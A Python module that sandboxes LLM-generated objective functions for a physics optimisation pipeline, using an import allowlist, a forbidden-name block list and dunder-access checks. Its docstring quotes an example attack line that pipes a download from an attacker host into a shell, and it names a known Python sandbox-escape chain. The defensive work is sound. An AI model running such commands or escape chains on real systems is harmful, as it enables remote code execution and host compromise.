"""H1: sandbox for LLM-written ObjectiveProgram source.

Every ObjectiveProgram runs inside the BO evaluator, on the same
process as the pipeline, at every iteration. Before this module,
`compile(source, exec)` gave the LLM's Python full access to the host's
builtins — `open`, `__import__`, `exec`, filesystem calls, subprocess
spawning — with only the LLM's own good behavior (guided by
_PROGRAM_SYSTEM_PROMPT) between "matches the canonical residual
pattern" and "runs `curl attacker.com | sh`".

Two enforcement layers:

1. **AST validation** at compile time (fast, catches most malicious code
   BEFORE `exec` runs). Rejects non-allowlisted imports, forbidden
   builtin names, and dunder attribute access — the classic
   `x.__class__.__mro__[1].__subclasses__()` sandbox-escape chain.

2. **Restricted execution environment** at runtime (belt-and-suspenders —
   enforces at runtime what a cleverly-crafted AST might slip past).
   Replaces `__builtins__` with a curated dict of known-safe names and
   installs a restricted `__import__` that rejects non-allowlisted
   modules.

**NOT enforced** (deferred to a follow-up):

- Wall-clock / CPU timeout. Python threads can't be cleanly interrupted
  from another thread, so a `while True: pass` inside an objective
  function hangs the BO worker. Real timeout needs subprocess isolation
  (each `run_objective_program` call is a subprocess with `resource.setrlimit`)
  or Unix `signal.SIGALRM` (not usable from a non-main thread — BO's
  evaluator runs on a worker thread). See `plan/ExecutionBackend.md`'s
  future work section — the same executor seam that will let simulations
  run remotely could also isolate objective programs.
- Memory ceiling. `resource.setrlimit(RLIMIT_AS)` again needs subprocess
  scoping. In-process, a program that allocates a giant list will OOM
  the host.
- Filesystem sandbox beyond banning `open`. If the LLM finds a way to
  synthesize a file handle without calling `open` (unlikely with the
  builtin allowlist below) it could still touch disk.

Called from :func:`compile_objective_program`; direct users should go
through that entry point rather than importing this module.
"""

from __future__ import annotations

import ast
import logging
from collections.abc import Callable
from typing import Any

logger = logging.getLogger(__name__)


# --- Allowlists --------------------------------------------------------------

# Modules the objective function is allowed to import. Widening beyond
# `math` was requested to unblock physicist-friendly programs: Cheetah's
# fields are torch tensors so the LLM currently has to `.item()` every
# value one-at-a-time; a per-element residual over a Pareto axis wants
# numpy vector ops; a chromaticity residual across an energy grid wants
# scipy interpolation. All four added modules are already Xopt transitive
# deps, so import cost is zero on any environment that runs BO. Adding a
# module here IS a real attack-surface widening — each import runs the
# target module's __init__ inside our process — but the alternative
# (LLM writes Python that can't touch the numeric libraries the pipeline
# is already built on) makes the M2 consumer-swap intent hollow.
#
# Additions should:
#   * already be installed as a transitive dep of the pipeline (no new
#     supply-chain surface)
#   * expose no obvious filesystem / subprocess / network sinks in their
#     top-level API
#   * have a physics-computation use case a physicist would actually
#     reach for in an objective function
#
# Future work (per user request): let the run's LLM system prompt or
# RunConfig declare a per-run conda/venv name; the executor resolves that
# env and dispatches the objective program subprocess against it. That's
# a bigger change (touches ExecutionBackend + cost tracking) — for now,
# ship a curated allowlist covering the packages Xopt already brings in.
_ALLOWED_IMPORTS: frozenset[str] = frozenset(
    {"math", "numpy", "scipy", "pandas", "torch"}
)

# Builtin names the objective function's namespace exposes. Everything
# NOT in this set is invisible to the sandboxed code, including all
# dangerous I/O helpers (`open`, `input`, `exec`, `eval`, `compile`,
# `__import__`, `breakpoint`, `exit`, `quit`) and the introspection
# escape hatches (`globals`, `locals`, `vars`, `dir`, `help`).
#
# `getattr` is INCLUDED (the canonical chromaticity pattern from
# `_PROGRAM_SYSTEM_PROMPT` uses `getattr(sim_output, 'chromaticity', None)`)
# but the AST walk rejects `getattr(x, '__foo__')` calls so it can't
# reach a dunder attribute — closes the classic sandbox escape.
_SAFE_BUILTINS: dict[str, Any] = {
    # numeric / math
    "abs": abs,
    "round": round,
    "min": min,
    "max": max,
    "sum": sum,
    "divmod": divmod,
    "pow": pow,
    # type constructors
    "float": float,
    "int": int,
    "bool": bool,
    "str": str,
    "list": list,
    "dict": dict,
    "tuple": tuple,
    "set": set,
    "frozenset": frozenset,
    # iteration + inspection (safe subset)
    "range": range,
    "enumerate": enumerate,
    "zip": zip,
    "map": map,
    "filter": filter,
    "sorted": sorted,
    "reversed": reversed,
    "iter": iter,
    "next": next,
    "len": len,
    "all": all,
    "any": any,
    # predicates / attribute reads (guarded at AST level for dunder access)
    "isinstance": isinstance,
    "hasattr": hasattr,
    "getattr": getattr,
    # exceptions (LLM may catch these in guarded ξ paths and defensive
    # fields-might-be-None checks; NameError enables catching
    # sandbox-restricted names cleanly rather than crashing BO on an
    # uncaught NameError from a stray `open(...)` call)
    "TypeError": TypeError,
    "ValueError": ValueError,
    "KeyError": KeyError,
    "IndexError": IndexError,
    "AttributeError": AttributeError,
    "NameError": NameError,
    "ArithmeticError": ArithmeticError,
    "ZeroDivisionError": ZeroDivisionError,
    "OverflowError": OverflowError,
    "RuntimeError": RuntimeError,
    "NotImplementedError": NotImplementedError,
    "StopIteration": StopIteration,
    "Exception": Exception,
    # constants
    "True": True,
    "False": False,
    "None": None,
}

# Names the AST walker rejects on sight. Kept intentionally narrow —
# these are names with ZERO legitimate use inside a physics-scoring
# function:
#   * exec / eval / compile — code injection.
#   * __import__ / __builtins__ — sandbox-escape entry points.
#   * globals / locals / vars / dir — namespace introspection escapes.
#   * setattr / delattr — mutating host-visible state.
#   * breakpoint — dev-time REPL entry.
#
# Deliberately EXCLUDED from the AST list: `open`, `input`, `exit`,
# `quit`, `help`. These aren't in :data:`_SAFE_BUILTINS`, so any USE
# of them at runtime NameErrors — the runtime layer is the defense.
# The AST layer skips them so a legitimate local variable named
# ``exit`` ("the exit point of the lattice") doesn't get rejected;
# that pattern shows up in the canonical R_16 example inside the LLM
# system prompt.
_FORBIDDEN_NAMES: frozenset[str] = frozenset(
    {
        "exec",
        "eval",
        "compile",
        "__import__",
        "__builtins__",
        "globals",
        "locals",
        "vars",
        "dir",
        "delattr",
        "setattr",
        "breakpoint",
    }
)


class SandboxViolationError(Exception):
    """Raised at compile time when the LLM's source violates the sandbox
    policy. The message names the specific violation + line number so
    the caller (or a downstream re-transform pass) can point the LLM at
    the exact fix."""


# --- AST layer ---------------------------------------------------------------


class _SandboxValidator(ast.NodeVisitor):
    """Walk the AST, collecting policy violations. Doesn't raise per-
    violation — returns the list so a single validation pass surfaces
    every problem at once (better UX for a downstream retry loop that
    would otherwise fix one violation and hit the next on the next
    attempt).
    """

    def __init__(self) -> None:
        self.violations: list[str] = []

    def _report(self, node: ast.AST, msg: str) -> None:
        line = getattr(node, "lineno", "?")
        self.violations.append(f"line {line}: {msg}")

    def visit_Import(self, node: ast.Import) -> None:
        for alias in node.names:
            top = alias.name.split(".", 1)[0]
            if top not in _ALLOWED_IMPORTS:
                self._report(
                    node,
                    f"import {alias.name!r} is not allowed (allowlist: "
                    f"{sorted(_ALLOWED_IMPORTS)})",
                )
        self.generic_visit(node)

    def visit_ImportFrom(self, node: ast.ImportFrom) -> None:
        module = (node.module or "").split(".", 1)[0]
        if module not in _ALLOWED_IMPORTS:
            self._report(
                node,
                f"from {node.module!r} import ... is not allowed (allowlist: "
                f"{sorted(_ALLOWED_IMPORTS)})",
            )
        self.generic_visit(node)

    def visit_Name(self, node: ast.Name) -> None:
        # A Name node can be a read (Load) or write (Store). Reads on
        # forbidden names are the escape vector; writes to a forbidden
        # name are also blocked (`__import__ = my_import` would let
        # subsequent code override the sandboxed import).
        if node.id in _FORBIDDEN_NAMES:
            self._report(
                node,
                f"use of {node.id!r} is not allowed inside an ObjectiveProgram",
            )
        self.generic_visit(node)

    def visit_Attribute(self, node: ast.Attribute) -> None:
        # Reject dunder attribute access — closes the classic
        # `x.__class__.__mro__[1].__subclasses__()` escape chain. The
        # LLM's legitimate access patterns (`sim_output.result.outgoing.beta_x_m`,
        # `sim_output.per_element_full[-1].name`) never touch dunders.
        if node.attr.startswith("__") and node.attr.endswith("__"):
            self._report(
                node,
                f"attribute access .{node.attr} (dunder) is not allowed",
            )
        self.generic_visit(node)

    def visit_Call(self, node: ast.Call) -> None:
        # Guard against `getattr(x, "__class__")` — the AST-level
        # dunder check above catches direct .foo access, but a string
        # literal passed to getattr bypasses that. Reject any call to
        # getattr/hasattr with a string arg that's a dunder.
        if isinstance(node.func, ast.Name) and node.func.id in {"getattr", "hasattr"}:
            for arg in node.args:
                if (
                    isinstance(arg, ast.Constant)
                    and isinstance(arg.value, str)
                    and arg.value.startswith("__")
                    and arg.value.endswith("__")
                ):
                    self._report(
                        node,
                        f"{node.func.id}(..., {arg.value!r}) targets a dunder attribute; "
                        "not allowed",
                    )
        self.generic_visit(node)


def validate_objective_source(source: str) -> list[str]:
    """Static-analyze ``source`` and return a list of policy violations
    (empty when the source is clean).

    Violation categories:
      * imports outside :data:`_ALLOWED_IMPORTS`
      * references to forbidden builtin names (``exec``, ``__import__``,
        etc. — see :data:`_FORBIDDEN_NAMES` for the tight list)
      * dunder attribute access (either as ``.foo`` or via
        ``getattr(x, "__foo__")``)

    Syntax errors propagate as raw :class:`SyntaxError` (not wrapped)
    so callers that specifically catch bad-parse errors keep working —
    the pre-H1 :func:`compile_objective_program` contract is preserved.

    Callers who want to reject on ANY violation should check the
    returned list for truthiness; :func:`compile_sandboxed` raises
    :class:`SandboxViolationError` when this list is non-empty.
    """
    tree = ast.parse(source)  # SyntaxError propagates raw — see docstring
    validator = _SandboxValidator()
    validator.visit(tree)
    return validator.violations


# --- Runtime layer -----------------------------------------------------------


def _restricted_import(name: str, *_args: Any, **_kwargs: Any) -> Any:
    """Replacement for ``__builtins__.__import__`` inside the sandbox.

    Only allows the modules in :data:`_ALLOWED_IMPORTS`; every other
    request raises :class:`ImportError`. The AST layer above catches
    static ``import X`` statements before this runs, but this is the
    belt-and-suspenders layer: dynamic imports via ``__import__("os")``
    (which the AST layer would reject as forbidden name access anyway)
    OR any indirection the AST walker somehow missed would land here.
    """
    top = name.split(".", 1)[0]
    if top in _ALLOWED_IMPORTS:
        import importlib

        return importlib.import_module(name)
    raise ImportError(
        f"import {name!r} is not allowed inside an ObjectiveProgram "
        f"(allowlist: {sorted(_ALLOWED_IMPORTS)})"
    )


def compile_sandboxed(
    source: str, name: str
) -> Callable[[Any], dict[str, float] | None]:
    """Validate + compile ``source`` and return the ``objective(sim_output)``
    callable, executing inside a restricted namespace.

    Raises:
      * :class:`SandboxViolationError` when the AST layer finds any
        policy violation. Error message lists ALL violations found so a
        downstream retry loop can fix everything at once.
      * :class:`ValueError` when the source parses cleanly but doesn't
        define a top-level callable named ``objective``.

    The returned callable holds a reference to the sandboxed namespace;
    invoking it re-enters the same restricted environment, so
    dynamically-imported modules from the compile phase can't leak into
    the run phase (there are no dynamic imports allowed anyway, but the
    invariant matters if the allowlist ever widens).
    """
    violations = validate_objective_source(source)
    if violations:
        raise SandboxViolationError(
            f"ObjectiveProgram {name!r} violates the sandbox policy:\n  "
            + "\n  ".join(violations)
        )

    # Build the restricted namespace. `__builtins__` gets replaced with
    # the curated dict + our restricted `__import__`; the module gets
    # no `__file__` / `__loader__` (which could otherwise let the LLM
    # read the source of the sandbox itself and reason about escapes).
    safe_builtins = dict(_SAFE_BUILTINS)
    safe_builtins["__import__"] = _restricted_import
    namespace: dict[str, Any] = {
        "__builtins__": safe_builtins,
        "__name__": f"<sandboxed_objective:{name}>",
    }
    code = compile(source, f"<objective:{name}>", "exec")
    exec(code, namespace)
    fn = namespace.get("objective")
    if fn is None or not callable(fn):
        raise ValueError(
            f"ObjectiveProgram {name!r} source did not define a "
            "callable named `objective`"
        )
    return fn
